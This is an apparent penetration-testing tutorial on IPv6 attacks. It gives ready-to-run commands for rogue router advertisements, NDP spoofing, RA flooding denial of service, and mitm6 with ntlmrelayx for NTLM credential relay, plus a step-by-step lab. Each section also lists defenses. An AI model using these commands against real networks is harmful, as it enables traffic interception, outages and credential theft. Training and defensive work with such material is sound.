# 17.02 — IPv6 Attacks

IPv6 is deployed alongside IPv4 in most modern networks, yet many security teams monitor and filter IPv4 while ignoring IPv6 entirely. This creates a persistent blind spot.

---

## OSI Layer Context

| Layer | Relevance |
|-------|-----------|
| **L7 Application** | IPv6-capable services, DHCPv6 |
| **L6 Presentation** | IPv6 address representation |
| **L5 Session** | ICMPv6 Neighbor Discovery Protocol (NDP) sessions |
| **L4 Transport** | TCP/UDP over IPv6 |
| **L3 Network** | IPv6 addressing (128-bit), ICMPv6, NDP, Router Advertisement |
| **L2 Data Link** | NDP replaces ARP at this boundary |
| **L1 Physical** | Dual-stack physical interfaces |

---

## Logical Order

```
1. Discover IPv6-enabled hosts on the network
2. Identify link-local and global unicast addresses
3. Test for Neighbor Discovery (NDP) spoofing
4. Test for rogue Router Advertisement attacks
5. Identify IPv6-only or dual-stack services not monitored
6. Test DHCPv6 spoofing
7. Document IPv6 attack surface
```

---

## Tools

### thc-ipv6 — The IPv6 Attack Toolkit

```bash
# Install
sudo apt install thc-ipv6 -y

# --- alive6: Discover IPv6 hosts ---
sudo alive6 eth0
# Sends ICMPv6 multicast ping to ff02::1 → all link-local hosts respond

# Scan a specific IPv6 prefix
sudo alive6 eth0 2001:db8::/64

# --- fake_router6: Rogue Router Advertisement ---
# Announce yourself as the default IPv6 router
# All hosts send their traffic through you → MitM
sudo fake_router6 eth0 2001:db8::/64

# Higher priority (wins over real router)
sudo fake_router6 eth0 2001:db8::/64 1500 00:11:22:33:44:55 65535

# --- fake_mld6: Fake Multicast Listener Discovery ---
sudo fake_mld6 eth0 ff02::1

# --- ndpspoof6: NDP Neighbor Advertisement spoofing (like ARP poisoning for IPv6) ---
sudo ndpspoof6 eth0 2001:db8::1 00:11:22:33:44:55

# --- flood_router6: Router Advertisement flood (DoS) ---
sudo flood_router6 eth0

# --- flood_solicitate6: NDP Neighbor Solicitation flood ---
sudo flood_solicitate6 eth0

# --- detect-new-ip6: Monitor for new IPv6 addresses ---
sudo detect-new-ip6 eth0

# --- trace6: IPv6 traceroute ---
sudo trace6 eth0 2001:db8::1

# --- dnssecwalk: DNSSEC zone walking ---
sudo dnssecwalk 8.8.8.8 example.com
```

**OSI Layer:** L3 (ICMPv6, NDP), L7 (DHCPv6, DNS)  
**Weakness exposed:** Rogue RA → all traffic routed through attacker; NDP spoofing → IPv6 MitM  
**Defense:** RA Guard on managed switches; IPv6 SEND (Secure NDP); DHCPv6 guard

---

### Parasite6 — NDP Spoofing (IPv6 ARP Poisoning)

```bash
# Respond to ALL NDP queries → become MitM for all IPv6 traffic
sudo parasite6 eth0

# Enable IP forwarding for IPv6
sudo sysctl -w net.ipv6.conf.all.forwarding=1

# Then capture traffic
sudo wireshark -i eth0 -f "ip6" &
```

**OSI Layer:** L3 (NDP)  
**Weakness exposed:** NDP has no authentication by default — same as ARP poisoning but for IPv6  
**Defense:** RA Guard; Neighbor Discovery Inspection (NDI); SeND (RFC 3971)

---

### Nmap IPv6 Scanning

```bash
# Scan IPv6 target
sudo nmap -6 2001:db8::1

# Discover link-local addresses on the LAN
sudo nmap -6 ff02::1%eth0

# Full scan of IPv6 host
sudo nmap -6 -sV -sC -O 2001:db8::1

# Ping sweep of IPv6 /64 network (impractical for full /64 — 2^64 addresses)
# Use alive6 instead for local segment

# From a known subnet (discovered via alive6)
sudo nmap -6 -sS 2001:db8:0:1::0/120   # scan 256-address range
```

---

### Responder IPv6 — LLMNR/NBT-NS + DHCPv6

```bash
# Responder handles IPv6 LLMNR and DHCPv6 automatically
sudo responder -I eth0 -wrdvP

# In IPv6 networks: LLMNR runs on ff02::1:3 (IPv6 multicast)
# DHCPv6 attackable via mitm6
```

---

### mitm6 — IPv6 MitM via DHCPv6

```bash
# Install
sudo apt install mitm6 -y
# Or: pip3 install mitm6

# Start mitm6 — sends rogue DHCPv6 responses to become DNS server
sudo mitm6 -d corp.local

# Combine with ntlmrelayx to relay credentials
# Terminal 1:
sudo mitm6 -d corp.local

# Terminal 2:
python3 /usr/share/doc/python3-impacket/examples/ntlmrelayx.py \
  -6 -t ldaps://192.168.1.10 -wh attacker.corp.local --delegate-access

# When Windows clients request DHCPv6 (happens every 30 min by default):
# → mitm6 gives them our IPv6 address as DNS
# → Clients resolve hostnames via our rogue DNS
# → We redirect them to our NTLM capture server
# → Credentials relayed to LDAP → create machine account with delegation
```

**OSI Layer:** L3 (DHCPv6, IPv6), L7 (DNS, LDAP/NTLM)  
**Weakness exposed:** Windows prefers IPv6 DNS → rogue DHCPv6 → NTLM relay without user interaction  
**Defense:** Disable IPv6 if not used; block DHCPv6 on ports where not needed; require LDAP signing

---

## Hands-On Lab Scenario

```bash
# Step 1 — Enable IPv6 and discover hosts
sudo sysctl -w net.ipv6.conf.all.forwarding=1
sudo alive6 eth0

# Step 2 — Rogue Router Advertisement
sudo fake_router6 eth0 2001:db8::/64
# All hosts now route IPv6 through Kali

# Step 3 — Capture IPv6 traffic
sudo wireshark -i eth0 -f "ip6" -w /tmp/ipv6_capture.pcap

# Step 4 — mitm6 + ntlmrelayx
sudo mitm6 -d corp.local &
python3 ntlmrelayx.py -6 -t ldaps://DC_IP --delegate-access

# Step 5 — Wait for Windows clients to renew DHCPv6 (or force renew)
# → Credentials/delegation captured

# Step 6 — Scan for IPv6-only services
sudo nmap -6 -sV $(sudo alive6 eth0 | awk '{print $1}')
```

---

## Security Weaknesses Summary

| Weakness | Impact | Mitigation |
|----------|--------|-----------|
| NDP has no authentication | NDP spoofing → IPv6 MitM | RA Guard; Neighbor Discovery Inspection |
| Rogue Router Advertisement accepted | Traffic hijacking, DoS | RA Guard on all access switch ports |
| Windows prefers IPv6 (mitm6) | NTLM relay without user action | Disable IPv6 on clients that don't use it; block DHCPv6 on non-IPv6 segments |
| IPv6 not monitored | Attacks invisible to IPv4-only security tools | Monitor both IPv4 and IPv6; dual-stack IDS/firewall rules |
| /64 too large to scan | Attackers use multicast to discover hosts | Monitor ICMPv6 multicast traffic; WIDS for IPv6 |
| IDS rules IPv4-only | IPv6 attacks bypass detection | Ensure IDS rules cover both stacks |
